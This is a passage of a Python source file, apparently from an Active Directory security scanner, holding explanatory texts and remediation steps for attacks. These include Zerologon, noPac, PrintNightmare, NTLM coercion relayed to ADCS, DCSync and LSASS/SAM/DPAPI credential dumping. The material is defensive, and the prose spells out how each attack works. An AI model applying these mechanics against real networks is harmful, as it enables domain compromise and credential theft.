            "RpcRemoteFindFirstPrinterChangeNotificationEx method lets a client ask "
            "a print server to notify it of print changes at a UNC path; when that "
            "path is attacker-controlled (\\\\attacker\\...), the print server "
            "{target} connects back and authenticates as its machine account. Any "
            "host running the Print Spooler service is exploitable, and spooler is "
            "enabled by default on many servers including domain controllers. "
            "{source_type} {source} triggers the callback against {target} over the "
            "\\PIPE\\spoolss named pipe and captures the machine-account "
            "authentication, which is then relayed (for example to ADCS ESC8, or to "
            "LDAP to configure resource-based constrained delegation) to escalate "
            "toward {target}."
        ),
        "remediation": (
            "Disable the Print Spooler service on every server that does not need "
            "to print, especially domain controllers: Set-Service -Name Spooler "
            "-StartupType Disabled; Stop-Service Spooler.",
            "Where the spooler must run, deploy the 'Allow Print Spooler to accept "
            "client connections' GPO set to Disabled to block remote print "
            "notifications.",
            "Enable SMB signing and enforce LDAP signing plus channel binding so a "
            "coerced machine authentication cannot be relayed.",
            "Prefer Kerberos over NTLM and remove ADCS HTTP web enrollment so the "
            "common relay targets are unavailable.",
        ),
    },
    "dfscoerce": {
        "short": (
            "{source} can force {target} to authenticate to an "
            "attacker-chosen host through the DFS Namespace Management protocol "
            "(MS-DFSNM), capturing or relaying the victim machine's credentials."
        ),
        "long": (
            "DFSCoerce abuses the Distributed File System Namespace Management "
            "protocol (MS-DFSNM), exposed by the DFS Namespace service on domain "
            "controllers through the \\PIPE\\netdfs named pipe. Its NetrDfsAddStdRoot "
            "and NetrDfsRemoveStdRoot methods take a server name; when it is set to "
            "an attacker-controlled host, {target} connects back and authenticates "
            "as its machine account. {source_type} {source} calls the method "
            "against {target} and captures that authentication, which is then "
            "relayed (classically to ADCS ESC8, or to LDAP for RBCD) to escalate "
            "toward {target}. DFSCoerce is valuable because the DFSNM service runs "
            "on domain controllers by default and, unlike the spooler, cannot "
            "simply be disabled without breaking DFS."
        ),
        "remediation": (
            "Because the DFS Namespace service cannot be disabled on a domain "
            "controller without breaking DFS, focus on blocking the relay: enable "
            "SMB signing everywhere and enforce LDAP signing plus channel binding "
            "on domain controllers.",
            "Prefer Kerberos over NTLM and, where possible, disable NTLM so a "
            "coerced machine authentication has nothing relayable.",
            "Remove ADCS HTTP web enrollment and enable Extended Protection for "
            "Authentication on any remaining enrollment endpoint so the common "
            "relay target is closed.",
            "Deploy RPC filters to restrict access to the MS-DFSNM interface to "
            "authorized management hosts where feasible.",
        ),
    },
    "coerceandrelayntlmtoadcs": {
        "short": (
            "{source} forces {target} to authenticate, "
            "relays that authentication to the CA's enrollment endpoint, and "
            "obtains a certificate for the victim, up to a domain controller."
        ),
        "long": (
            "This is the full coercion-plus-relay chain against Active Directory "
            "Certificate Services. {source_type} {source} first coerces {target} "
            "into authenticating to an attacker-controlled listener using any "
            "coercion primitive (MS-EFSRPC / PetitPotam, MS-RPRN / PrinterBug, or "
            "MS-DFSNM / DFSCoerce). The victim authenticates as its machine "
            "account, and because the CA's web-enrollment (ESC8) or ICPR RPC "
            "(ESC11) endpoint accepts NTLM without channel binding, that "
            "authentication is relayed straight to the CA and used to request a "
            "client authentication certificate as the victim. When the coerced "
            "victim is a domain controller, the resulting certificate authenticates "
            "the DC machine account and permits directory replication: a direct "
            "path to compromise of {target}. The relay needs only a valid domain "
            "identity, so it is cross-forest capable."
        ),
        "remediation": (
            "Close the relay target: remove ADCS HTTP web enrollment, require "
            "HTTPS with Extended Protection for Authentication on any enrollment "
            "site, and enable RPC request encryption on the CA (ESC8 / ESC11 "
            "hardening).",
            "Enforce SMB signing everywhere and LDAP signing plus channel binding "
            "on domain controllers so relayed authentication is rejected.",
            "Reduce the coercion surface: disable the Print Spooler on servers that "
            "do not print and apply Microsoft's EFSRPC coercion guidance "
            "(KB5005413).",
            "Prefer Kerberos over NTLM, and disable NTLM where feasible, so a "
            "coerced authentication yields nothing that can be relayed.",
        ),
    },
    "zerologon": {
        "short": (
            "{source} can exploit a Netlogon "
            "cryptographic flaw to reset the domain controller {target}'s machine "
            "account password to empty and seize the domain."
        ),
        "long": (
            "Zerologon (CVE-2020-1472) is a cryptographic flaw in the Netlogon "
            "Remote Protocol (MS-NRPC). The protocol's AES-CFB8 authentication uses "
            "an all-zero initialization vector, so roughly one in 256 attempts with "
            "an all-zero client challenge and credential authenticates successfully "
            "with no knowledge of the machine's password. An unauthenticated "
            "attacker with network access to a domain controller can therefore, "
            "after a few hundred attempts, authenticate as the DC and then use "
            "Netlogon to reset the DC's own machine account password to an empty "
            "value in Active Directory. With the DC account effectively taken over, "
            "the attacker replicates directory secrets (including the krbtgt hash) "
            "and compromises the entire domain of {target}. Resetting a DC's "
            "machine password is destructive: it desynchronizes the DC from AD and "
            "can break authentication domain-wide if not carefully restored, so "
            "ADscan reports the exposure but does not execute the reset."
        ),
        "remediation": (
            "Apply the August 2020 (and later) cumulative updates on every domain "
            "controller so CVE-2020-1472 is fixed, then confirm they are running.",
            "Enable Netlogon secure-channel enforcement mode "
            "(FullSecureChannelProtection = 1) so vulnerable Netlogon connections "
            "are rejected outright.",
            "Review the DC machine account password age (Get-ADComputer -Identity "
            "<dc> -Properties PwdLastSet) and reset it deliberately if a Zerologon "
            "attempt is suspected, following Microsoft's guidance to keep AD and "
            "the local secret in sync.",
            "Monitor for Netlogon authentication anomalies and the associated "
            "machine-account change events (Event ID 4742) on domain controllers.",
        ),
    },
    "nopac": {
        "short": (
            "{source} creates a machine account, "
            "renames it to impersonate a domain controller, and requests a "
            "service ticket that grants domain-admin-level access to {target}."
        ),
        "long": (
            "noPac chains two Kerberos flaws, CVE-2021-42278 (sAMAccountName "
            "spoofing) and CVE-2021-42287 (KDC ticket confusion). By default any "
            "authenticated user can create machine accounts (ms-DS-"
            "MachineAccountQuota is 10). {source_type} {source} creates a computer "
            "account, then renames its sAMAccountName to match a domain "
            "controller's name but without the trailing '$'. It requests a TGT for "
            "that name, then deletes or renames the account. When it presents the "
            "TGT for an S4U2self service ticket, the KDC cannot find the exact name "
            "and falls back to appending '$', resolving to the real DC, so it "
            "issues a service ticket whose PAC identifies the caller as the domain "
            "controller. The attacker uses that ticket to act with DC privileges "
            "against {target}, typically replicating directory secrets. Because the "
            "technique manipulates and deletes domain accounts, ADscan reports the "
            "exposure but does not execute it."
        ),
        "remediation": (
            "Apply the November 2021 cumulative updates (KB5008102, KB5008380, "
            "KB5008602) on all domain controllers so CVE-2021-42278 and "
            "CVE-2021-42287 are fixed.",
            "Set ms-DS-MachineAccountQuota to 0 so ordinary users cannot create "
            "the machine account the attack depends on (Set-ADDomain -Identity "
            "<domain> -Replace @{'ms-DS-MachineAccountQuota'=0}); delegate "
            "computer creation to a defined admin group instead.",
            "Audit machine-account creations and sAMAccountName changes (Event IDs "
            "4741 and 4781) so a spoofing attempt is detected.",
            "Add privileged accounts to Protected Users and monitor for Kerberos "
            "ticket anomalies (Event IDs 4768 / 4769) referencing renamed machine "
            "accounts.",
        ),
    },
    "ms17-010": {
        "short": (
            "{source} can exploit an SMBv1 memory "
            "corruption flaw on {target} to run code remotely as SYSTEM without "
            "authentication."
        ),
        "long": (
            "MS17-010 (EternalBlue) is a set of remote code execution "
            "vulnerabilities in Microsoft's SMBv1 server. A crafted sequence of "
            "SMBv1 packets triggers a pool memory corruption in srv.sys, letting an "
            "unauthenticated attacker on the network execute arbitrary code in "
            "kernel context (SYSTEM) on the target {target}. {source_type} "
            "{source} needs only network access to TCP 445 with SMBv1 enabled; no "
            "credentials are required. It is the exploit behind WannaCry and "
            "NotPetya. Because the exploit corrupts kernel memory it can crash the "
            "target (a bluescreen) if it fails, which makes it disruptive against "
            "production systems. It remains present wherever legacy SMBv1 has not "
            "been removed."
        ),
        "remediation": (
            "Disable and remove SMBv1 on every host (Disable-WindowsOptionalFeature "
            "-Online -FeatureName SMB1Protocol; Set-SmbServerConfiguration "
            "-EnableSMB1Protocol $false): this removes the vulnerable protocol "
            "rather than only patching it.",
            "Apply the MS17-010 security update (KB4013389 and its rollups) on any "
            "system that must retain SMBv1 temporarily.",
            "Restrict SMB (TCP 445) at the network boundary and between segments so "
            "legacy hosts are not reachable from untrusted networks.",
            "Inventory and decommission the legacy systems that still require "
            "SMBv1, since a single unpatched host remains a wormable entry point.",
        ),
    },
    "printnightmare": {
        "short": (
            "{source} can abuse the Print Spooler "
            "on {target} to load an attacker-supplied driver and run code as "
            "SYSTEM, or gain code execution on a remote spooler."
        ),
        "long": (
            "PrintNightmare (CVE-2021-34527, with CVE-2021-1675) is a flaw in the "
            "Windows Print Spooler service. The RpcAddPrinterDriverEx method fails "
            "to properly validate that a caller adding a printer driver has the "
            "required privilege, so an authenticated user can direct the spooler to "
            "load an arbitrary DLL 'driver' from a local or remote path. Because "
            "the spooler runs as SYSTEM, the loaded code executes with full local "
            "privileges: local privilege escalation on the host, and remote code "
            "execution when the vulnerable spooler is targeted over the network. "
            "{source_type} {source} exploits {target}'s spooler to run code as "
            "SYSTEM; on a domain controller that is immediate domain compromise. "
            "Loading a driver into a live SYSTEM service is disruptive and can "
            "destabilize the host, so ADscan reports the exposure but does not "
            "execute it."
        ),
        "remediation": (
            "Disable the Print Spooler service on every server that does not need "
            "to print, especially domain controllers (Set-Service -Name Spooler "
            "-StartupType Disabled; Stop-Service Spooler).",
            "Apply the CVE-2021-34527 security updates and enforce the point-and-"
            "print restrictions GPO so only administrators can install printer "
            "drivers (RestrictDriverInstallationToAdministrators = 1).",
            "Where the spooler must run, block remote connections to it via the "
            "'Allow Print Spooler to accept client connections' GPO set to "
            "Disabled.",
            "Monitor for spooler driver-load events (Microsoft-Windows-PrintService "
            "Event ID 316) that indicate an unexpected driver was added.",
        ),
    },
    # ─────────────────────────────────────────────────────────────────────── #
    # BEGIN Tier-2 didactic overlays (concurrent-edit friendly — do NOT reorder
    # or reformat existing overlays above; this is an append-only union block).
    # Lateral movement / access · DCSync + secret-dump primitives · ACL control ·
    # delegation / cross-forest · MSSQL escalation.
    # ─────────────────────────────────────────────────────────────────────── #
    "adminto": {
        "short": (
            "{source} holds local administrator rights on {target}, so it can log "
            "on and run code as SYSTEM and harvest every credential cached on that "
            "host."
        ),
        "long": (
            "Local administrator membership on a host lets an account run code on "
            "that machine as SYSTEM. {source_type} {source} that is a local admin on {target} can "
            "authenticate over SMB to the ADMIN$/C$ shares, install and start a "
            "service, schedule a task, or invoke WMI/DCOM to execute commands as "
            "NT AUTHORITY\\SYSTEM. From SYSTEM it can read the SAM and LSA secrets, "
            "dump credentials cached in LSASS, and steal the tokens of any other "
            "user currently logged on, turning one admin relationship into a "
            "foothold for lateral movement across the domain. The right is granted "
            "either by explicit membership in the host's local Administrators group "
            "or by a domain group nested into it (often through a widely-scoped "
            "GPO-pushed 'workstation admins' group), which is why a single "
            "over-broad group can expose hundreds of machines at once."
        ),
        "remediation": (
            "Enumerate the effective local administrators on the host and remove every principal that does not require them: Invoke-Command -ComputerName {target_hostname} -ScriptBlock { Get-LocalGroupMember -Group 'Administrators' }.",
            "Replace broad, GPO-pushed 'all workstation admins' groups with narrowly-scoped, per-tier groups so a single group cannot make one account admin on hundreds of machines; audit the nesting with Get-ADGroupMember -Recursive.",
            "Deploy LAPS so each host has a unique, rotated local Administrator password, removing the shared-local-admin lateral-movement path.",
            "Enforce tier separation (ESAE): Tier-0 admins must never log on to Tier-1/Tier-2 hosts, so their credentials are never cached where a member-server compromise can reach them. Monitor Event IDs 4624/4672 for privileged logons to unexpected hosts.",
        ),
    },
    "canrdp": {
        "short": (
            "{source} can open an interactive Remote Desktop session on {target}, "
            "landing a live desktop it can use to run tooling and reach further into "
            "the network."
        ),
        "long": (
            "Membership in the Remote Desktop Users group (or local administrator "
            "rights) lets {source_type} {source} establish an interactive RDP "
            "session on {target}. An interactive logon is more powerful than a "
            "network logon: the account gets a full desktop, its credentials are "
            "cached in LSASS for the life of the session, and any other user "
            "already logged on interactively has their tokens and cached secrets "
            "exposed to anyone who reaches SYSTEM on that box. RDP is a sanctioned "
            "administration channel, so the traffic itself blends in: the risk is "
            "who can reach it and what privilege they land with. If Restricted "
            "Admin mode is not enforced, the interactive credentials are recoverable, "
            "making a single RDP foothold a pivot for credential theft and onward "
            "lateral movement."
        ),
        "remediation": (
            "Review the Remote Desktop Users group on the host and remove principals that do not need interactive access: Invoke-Command -ComputerName {target_hostname} -ScriptBlock { Get-LocalGroupMember -Group 'Remote Desktop Users' }.",
            "Require Network Level Authentication and, for administrative RDP, enable Restricted Admin mode (Set-ItemProperty 'HKLM:\\System\\CurrentControlSet\\Control\\Lsa' -Name DisableRestrictedAdmin -Value 0) so credentials are not left recoverable in the session.",
            "Restrict which source hosts may reach TCP 3389 with a host firewall / network segmentation rule so RDP is not exposed broadly across the estate.",
            "Add high-value accounts to the Protected Users group and enforce tier separation so Tier-0 credentials never RDP into member servers. Monitor Event IDs 4624 (logon type 10) and 4778 for interactive RDP sessions.",
        ),
    },
    "canpsremote": {
        "short": (
            "{source} can run PowerShell remotely on {target} over WinRM, executing "
            "code at the privilege it lands with through a legitimate management "
            "channel."
        ),
        "long": (
            "Windows Remote Management (WinRM/PowerShell Remoting) lets "
            "{source_type} {source} open a remote PowerShell session on {target} "
            "and run commands there. Access is granted by membership in the Remote "
            "Management Users group or by local administrator rights, and the code "
            "runs with the privilege of the connecting account: full SYSTEM-capable "
            "control when that account is a local admin. Because WinRM is the "
            "sanctioned remote-administration protocol (ports 5985/5986), the "
            "activity looks like normal operations, which is exactly why it is a "
            "favoured lateral-movement channel: an attacker who lands a remote "
            "session can load tooling in memory, harvest cached credentials, and "
            "pivot to the next host without dropping a service or a binary the way "
            "noisier techniques do."
        ),
        "remediation": (
            "Audit the Remote Management Users group on the host and remove principals that do not need remote PowerShell: Invoke-Command -ComputerName {target_hostname} -ScriptBlock { Get-LocalGroupMember -Group 'Remote Management Users' }.",
            "Restrict the PowerShell endpoint permission (Get-PSSessionConfiguration | Set-PSSessionConfiguration) to the specific administration group, and prefer constrained (JEA) session configurations that expose only the cmdlets a role needs.",
            "Limit which source hosts may reach TCP 5985/5986 through the host firewall, and require HTTPS (5986) so remoting credentials and traffic are encrypted end to end.",
            "Enable PowerShell script-block and module logging (Event ID 4104) plus WinRM operational logging so remote execution is recorded, and enforce tier separation so Tier-0 accounts never remote into member servers.",
        ),
    },
    "executedcom": {
        "short": (
            "{source} can trigger remote code execution on {target} through a DCOM "
            "object, running commands via an RPC channel with a lighter footprint "
            "than a service install."
        ),
        "long": (
            "Distributed COM lets one host instantiate and drive COM objects on "
            "another. Several shipped objects (for example the MMC20.Application "
            "class or the ShellWindows/ShellBrowserWindow objects) expose methods "
            "that ultimately spawn a process, so an account with local administrator "
            "rights on {target} (here {source}) can call one of those methods "
            "over the DCE/RPC endpoint and have it launch a command for it. DCOM "
            "execution does not install a service (unlike the classic PsExec route) "
            "and its RPC signatures are less widely alerted on, which makes it a "
            "quieter lateral-movement primitive on hosts running an EDR that "
            "baselines service creation. The prerequisite is the same as most "
            "member-server code execution: administrative access on the target, "
            "reachable over RPC (TCP 135 plus the dynamic port range)."
        ),
        "remediation": (
            "Remove unnecessary local administrator rights on the host (the prerequisite for DCOM execution): Invoke-Command -ComputerName {target_hostname} -ScriptBlock { Get-LocalGroupMember -Group 'Administrators' }.",
            "Tighten DCOM launch and activation permissions via dcomcnfg (Component Services > DCOM Config) so only required identities can remotely activate COM objects, and remove Everyone/Authenticated Users from Remote Launch/Remote Activation where present.",
            "Restrict RPC exposure: limit which source hosts may reach TCP 135 and the dynamic RPC range through host firewall rules and network segmentation.",
            "Monitor Event ID 4688 (process creation) for anomalous children of dllhost.exe / mmc.exe / explorer.exe on servers, which is the signature of DCOM-driven execution, and correlate with Event 4624 network logons.",
        ),
    },
    "hassession": {
        "short": (
            "A higher-tier account has an active logon session on a lower-tier "
            "host, so an attacker with admin on that host can impersonate the "
            "account by scheduling a task under its session, or read its "
            "credentials from memory, and inherit its higher-tier privileges."
        ),
        "long": (
            "When a privileged account logs on to a host of lower trust than itself (a "
            "Tier 0 account on a Tier 1 server or Tier 2 workstation, or a Tier 1 "
            "server admin on a Tier 2 workstation), its logon session and cached "
            "credentials live on that host for the life of the session. If an attacker "
            "already holds administrator rights on that host, it can impersonate that "
            "account without ever knowing its password: it registers a scheduled task "
            "whose principal is the account's interactive logon session, and when the "
            "task runs it executes as that account. This turns a lower-tier host "
            "compromise into control of whichever higher-tier account happened to be "
            "logged on there, which is exactly why a session that crosses a tier "
            "boundary downward is a tiered-admin violation. The session is discovered "
            "by enumerating logged-on users on the host; the abuse needs local admin "
            "plus the Task Scheduler RPC interface reachable on the target."
        ),
        # The session HOST is this edge's SOURCE: HasSession is drawn
        # ``computer -> user`` (the host holds the user's session). The commands
        # used {target_hostname}, which named the user's host field (empty for a
        # user) and printed ``<target-hostname>`` where the scan knew the host.
        "remediation": (
            "Enforce tier separation (ESAE): a higher-tier account must never log on interactively to a lower-tier host (a Tier 0 account to a Tier 1/Tier 2 host, or a Tier 1 admin to a Tier 2 workstation), so its session and cached credentials are never exposed where a lower-tier compromise can reach them.",
            "Add the exposed higher-tier accounts to the Protected Users group, which prevents credential caching and delegation of those accounts on the hosts they touch.",
            "Configure 'Deny log on locally' and 'Deny log on through Remote Desktop Services' user-rights GPOs for the higher-tier groups on the lower-tier hosts, and bind privileged logon to Authentication Policy Silos so a higher-tier account can only obtain a Kerberos TGT from same-tier hosts.",
            "Monitor Event ID 4698 (scheduled task created) and 4624/4672 (privileged logon) on the lower-tier hosts; a task registered under another account's session, or a higher-tier logon to a lower-tier host, should be investigated immediately.",
        ),
    },
    "scheduledtask": {
        "short": (
            "With administrator rights on the session host, an attacker registers a scheduled task whose "
            "principal is a logged-on user's session, so the task runs as that user "
            "and impersonates them."
        ),
        "long": (
            "The Windows Task Scheduler can register a task to run in the context of "
            "an existing interactive logon session. An attacker holding "
            "administrator rights on the session host uses this as an impersonation "
            "primitive: it creates a task bound to the logon session of a user who "
            "is currently signed in (for example a privileged operator) and when "
            "the task fires it executes with that user's token and privileges, "
            "without the attacker ever recovering a password or hash. It is the "
            "concrete abuse behind an observed high-value session on a host: local "
            "admin plus the Task Scheduler RPC interface is enough to convert "
            "'someone privileged is logged on here' into 'I am now acting as that "
            "someone'. The technique is a standard lateral-movement / privilege-"
            "inheritance step once a member server is under control."
        ),
        "remediation": (
            "Restrict local administrator rights on the host (the prerequisite): Invoke-Command -ComputerName {target_hostname} -ScriptBlock { Get-LocalGroupMember -Group 'Administrators' }, removing every principal that does not require them.",
            "Enforce tier separation so privileged accounts do not maintain interactive sessions on member servers where a local-admin compromise could impersonate them via a scheduled task.",
            "Enable Task Scheduler operational logging and audit task creation (Event ID 4698); alert on tasks whose principal is a logged-on user session and that were not created by a change-managed process.",
            "Add high-value accounts to Protected Users and apply 'Deny log on locally' GPOs for Tier-0 groups on non-Tier-0 hosts to shrink the set of sessions worth impersonating.",
        ),
    },
    "getchanges": {
        "short": (
            "{source} holds the DS-Replication-Get-Changes right on {target}; on its "
            "own it is partial, but combined with Get-Changes-All it enables DCSync "
            "to replicate secrets."
        ),
        "long": (
            "DCSync abuses the directory replication protocol (MS-DRSR) that domain "
            "controllers use to synchronise with one another: a principal holding "
            "the replication control-access rights can ask a DC to replicate "
            "account data as if it were another DC, receiving credential material "
            "without touching the ntds.dit file directly. DS-Replication-Get-Changes "
            "is the FIRST of the two rights that combine to make this possible: by "
            "itself it authorises replication of standard object attributes but not "
            "the secret attributes. It becomes dangerous when {source_type} {source} "
            "ALSO holds DS-Replication-Get-Changes-All on {target} (the domain "
            "object): the pair together lets the replication request pull secret "
            "attributes such as password hashes. This right is normally held only by "
            "Domain Controllers, Domain Admins, and Enterprise Admins, so finding it "
            "granted to any other principal on the domain head is a serious "
            "misconfiguration."
        ),
        "remediation": (
            "List every principal holding the replication rights on the domain object and remove any that is not a Domain Controller: (Get-Acl \"AD:$((Get-ADDomain).DistinguishedName)\").Access | Where-Object { $_.ObjectType -in '1131f6aa-9c07-11d1-f79f-00c04fc2dcd2','1131f6ad-9c07-11d1-f79f-00c04fc2dcd2' }.",
            'Revoke the delegated ACE with dsacls on the domain head (dsacls "{target_dn}" /R "{source_identity}") so only the built-in Domain Controllers group, Domain Admins, and Enterprise Admins retain Get-Changes / Get-Changes-All.',
            "Investigate how the right was delegated (a misconfigured GPO, an over-broad delegation wizard run, or a legacy sync account) and correct the source so it is not re-applied.",
            "Enable directory-service-access auditing and alert on Event ID 4662 with the replication access mask from any principal that is not a domain controller: that is the DCSync signature.",
        ),
    },
    "getchangesall": {
        "short": (
            "{source} holds DS-Replication-Get-Changes-All on {target}: the right "
            "that unlocks SECRET attributes in replication, so paired with "
            "Get-Changes it enables full DCSync of password hashes."
        ),
        "long": (
            "DS-Replication-Get-Changes-All is the SECOND and decisive replication "
            "control-access right in the DCSync pair. Where plain Get-Changes "
            "authorises replication of ordinary attributes, Get-Changes-All is what "
            "authorises replication of the SECRET attributes: unicodePwd, the NTLM "
            "and Kerberos keys, supplemental credentials, for any account in the "
            "domain, including krbtgt. When {source_type} {source} holds this right "
            "on {target} (the domain object) together with Get-Changes, it can issue "
            "a replication request over MS-DRSR and receive every credential hash in "
            "the directory without dumping ntds.dit on disk. Extracting the krbtgt "
            "key from that data is full, persistent domain compromise (Golden "
            "Tickets). This right is meant to exist only on Domain Controllers, "
            "Domain Admins, and Enterprise Admins, so its presence on any other "
            "principal is the highest-severity ACL finding on the domain head."
        ),
        "remediation": (
            "Enumerate every principal holding Get-Changes-All on the domain object and remove any that is not a Domain Controller: (Get-Acl \"AD:$((Get-ADDomain).DistinguishedName)\").Access | Where-Object { $_.ObjectType -eq '1131f6ad-9c07-11d1-f79f-00c04fc2dcd2' }.",
            'Revoke the offending ACE with dsacls (dsacls "{target_dn}" /R "{source_identity}") so replication of secret attributes is restricted to Domain Controllers, Domain Admins, and Enterprise Admins.',
            "Because this right permits krbtgt extraction, treat any past exposure as full domain compromise: after removing the ACE, rotate the krbtgt account password twice (with the replication interval between resets) to invalidate any forged Golden Tickets.",
            "Alert on Event ID 4662 carrying the replication access mask from any non-DC principal, and correct the delegation source (GPO / delegation wizard / legacy account) that granted the right.",
        ),
    },
    "getchangesinfilteredset": {
        "short": (
            "{source} holds DS-Replication-Get-Changes-In-Filtered-Set on {target}, "
            "a supplemental replication right that exposes filtered-attribute-set "
            "data (e.g. LAPS) some directories protect from ordinary DCSync."
        ),
        "long": (
            "The Filtered Attribute Set (FAS) is a group of confidential attributes "
            "that domain controllers do NOT replicate to Read-Only Domain "
            "Controllers, and that plain DCSync (Get-Changes + Get-Changes-All) does "
            "not necessarily return. DS-Replication-Get-Changes-In-Filtered-Set is "
            "the extra control-access right that authorises replication of that "
            "filtered set. It matters because confidential secrets (notably the "
            "LAPS local-admin password attribute and other sensitive custom "
            "attributes) can live in the FAS. When {source_type} {source} holds "
            "this right on {target} in addition to the standard replication rights, "
            "its DCSync can also pull the filtered attributes, widening the secret "
            "exposure beyond ordinary account hashes. Like the other two "
            "replication rights it is intended for Domain Controllers only, so a "
            "delegation of it to any other principal is a misconfiguration to "
            "correct."
        ),
        "remediation": (
            "Enumerate every principal granted DS-Replication-Get-Changes-In-Filtered-Set on the domain object and remove any non-Domain-Controller: (Get-Acl \"AD:$((Get-ADDomain).DistinguishedName)\").Access | Where-Object { $_.ObjectType -eq '89e95b76-444d-4c62-991a-0facbeda640c' }.",
            "Revoke the delegated ACE with dsacls on the domain head so the filtered-set replication right is restricted to Domain Controllers alongside the other two replication rights.",
            "Because the filtered set can carry LAPS and other confidential attributes, rotate any LAPS-managed local passwords that were exposed while the right was misconfigured (Reset-AdmPwdPassword / Reset-LapsPassword).",
            "Audit Event ID 4662 for replication access from non-DC principals and correct the delegation source that granted the right.",
        ),
    },
    "dumplsa": {
        "short": (
            "With SYSTEM on {target}, an attacker reads the LSA secrets from the "
            "SECURITY registry hive, recovering service-account passwords, cached "
            "credentials, and the host's own machine-account key."
        ),
        "long": (
            "The Local Security Authority stores a set of persistent secrets in the "
            "SECURITY registry hive: the plaintext passwords of services configured "
            "to run as a domain account, DPAPI machine keys, auto-logon "
            "credentials, and the computer's own machine-account key. An attacker "
            "who reaches SYSTEM on {target} can read the SECURITY and SYSTEM hives "
            "and decrypt these LSA secrets offline. This is a distinct source from "
            "LSASS process memory: LSA secrets are on disk in the registry and "
            "survive reboots, so they yield persistent service-account and "
            "machine-account credentials even when no interesting user is currently "
            "logged on. A recovered service-account password is often a domain "
            "credential that unlocks further lateral movement, and the "
            "machine-account key enables Kerberos actions as the host. The "
            "prerequisite is administrative (SYSTEM) access on the target."
        ),
        "remediation": (
            "Inventory services running under domain accounts on the host (Get-CimInstance Win32_Service | Where-Object { $_.StartName -like '*\\*' }) and migrate them to Group Managed Service Accounts (gMSA), whose passwords are managed by the domain and never stored as recoverable LSA secrets.",
            "Rotate every service-account password that was ever configured on a host an attacker could reach, treating the exposed values as compromised.",
            "Restrict local administrator rights on member servers and enforce tier separation so an attacker cannot reach SYSTEM to read the SECURITY hive in the first place.",
            "Monitor Event IDs 4656/4663 for handle/access requests to the SECURITY and SYSTEM registry hives and Event 4688 for the tooling that reads them, and alert on remote registry access outside change windows.",
        ),
    },
    "dumpsam": {
        "short": (
            "With SYSTEM on {target}, an attacker reads the SAM database and recovers "
            "the password hashes of every LOCAL account on that host, including the "
            "built-in Administrator."
        ),
        "long": (
            "The Security Account Manager database holds the password hashes of the "
            "host's LOCAL accounts, and it lives in the SAM registry hive, encrypted "
            "with a key assembled from the SYSTEM hive. An attacker who reaches SYSTEM "
            "on {target} can read both hives and recover those hashes offline. The "
            "hashes are not domain credentials, so this is not a direct route to the "
            "directory. What makes it valuable is reuse: where a local administrator "
            "password was set from a single image or script, the same hash authenticates "
            "to every host built the same way, and because NTLM accepts the hash "
            "directly there is nothing to crack first. That turns one compromised "
            "workstation into administrative access across a fleet, which is the usual "
            "path from a single foothold to broad reach. Windows LAPS removes the reuse "
            "by giving every machine a different, rotated password. The prerequisite is "
            "administrative (SYSTEM) access on the target."
        ),
        "remediation": (
            "Deploy Windows LAPS so every machine holds a different, automatically rotated local administrator password, and confirm coverage per host with Get-LapsADPassword -Identity <computer>; a recovered hash then opens one machine instead of the fleet.",
            "Audit the local accounts that exist on the host (Get-LocalUser | Select-Object Name, Enabled, PasswordLastSet), disable the ones nobody uses, and keep the built-in Administrator disabled where it is not required.",
            "Leave LocalAccountTokenFilterPolicy at its default so local accounts cannot authenticate remotely, which removes the reuse value of a recovered local hash even where one is shared.",
            "Restrict local administrator rights on member servers and workstations, disable Remote Registry where it is not needed, and audit Event IDs 4656/4663 for handle and access requests against the SAM and SYSTEM registry hives.",
        ),
    },
    "dumplsass": {
        "short": (
            "With SYSTEM on {target}, an attacker reads the LSASS process memory and "
            "recovers the plaintext passwords, NTLM hashes, and Kerberos tickets of "
            "every account currently logged on."
        ),
        "long": (
            "The Local Security Authority Subsystem Service (lsass.exe) holds, in "
            "memory, the credential material of every session on the host: NTLM "
            "hashes, Kerberos TGTs and keys, and (depending on configuration) "
            "cleartext passwords. An attacker who reaches SYSTEM on {target} can "
            "read that process memory and extract those credentials, immediately "
            "harvesting the secrets of any privileged user who has logged on there. "
            "This is the classic pivot that turns one host into many: dump LSASS on "
            "a member server where a domain admin recently authenticated and you "
            "hold that admin's credentials. Modern EDR in blocking mode intercepts "
            "direct reads of LSASS, so on a monitored host this step may be blocked "
            "or alert loudly; safer alternatives that avoid touching LSASS include "
            "reading LSA secrets from the registry, DPAPI offline, or fetching "
            "gMSA/LAPS material over the directory. The prerequisite is "
            "administrative (SYSTEM) access on the target."
        ),
        "remediation": (
            "Enable LSA Protection (RunAsPPL) via GPO (Computer Configuration > Policies > Administrative Templates > System > Local Security Authority) so LSASS runs as a protected process and its memory cannot be read by ordinary admin tooling.",
            "Deploy Credential Guard on supported hosts (verified with Get-CimInstance Win32_DeviceGuard) so NTLM hashes and Kerberos keys are isolated in a virtualized secure world outside LSASS.",
            "Enforce tier separation and add Tier-0 accounts to Protected Users so privileged credentials are never cached in LSASS on member servers where a local-admin compromise could read them.",
            "Restrict local administrator rights and monitor Event ID 4656/4663 for process-access handles to lsass.exe with read rights, which is the credential-dumping signature.",
        ),
    },
    "dumpdpapi": {
        "short": (
            "With admin on {target}, an attacker recovers DPAPI master keys and "
            "decrypts the user secrets DPAPI protects: saved browser and RDP "
            "passwords, credentials in Credential Manager, and more."
        ),
        "long": (
            "The Data Protection API (DPAPI) is what Windows uses to encrypt "
            "per-user secrets at rest: passwords saved in browsers, RDP connection "
            "credentials, Wi-Fi keys, and anything stored via Credential Manager. "
            "Each user's secrets are protected by a DPAPI master key, which is "
            "itself derived from the user's password (or, for domain accounts, "
            "recoverable via the domain's DPAPI backup key held on the DC). An "
            "attacker with administrative access on {target} can harvest the "
            "encrypted master keys and credential blobs from the user profile and "
            "decrypt them, either by knowing the user's password, by extracting the "
            "master key from LSASS while the user is logged on, or, most powerfully, "
            "by using the domain DPAPI backup key to decrypt ANY domain user's DPAPI "
            "secrets. This yields cleartext application and service credentials that "
            "are invisible to hash-based defences. The prerequisite is admin on the "
            "host holding the profile (or the domain backup key for the domain-wide "
            "route)."
        ),
        "remediation": (
            "Protect the domain DPAPI backup key: it is stored on the domain controllers and decrypts every domain user's DPAPI secrets, so treat its exposure as domain-wide credential compromise and restrict DA-level access to DCs.",
            "Discourage storing recoverable secrets in DPAPI-protected stores where possible: disable browser password saving via policy and prefer an enterprise secret manager for service credentials.",
            "Enforce tier separation and Protected Users so a privileged user's DPAPI master key is not present in LSASS on member servers a local-admin compromise can reach.",
            "Monitor Event ID 4662 for reads of the domain DPAPI backup key object (BCKUPKEY) and Event 4663 for access to the Protect\\ profile folders; alert on backup-key export outside change windows.",
        ),
    },
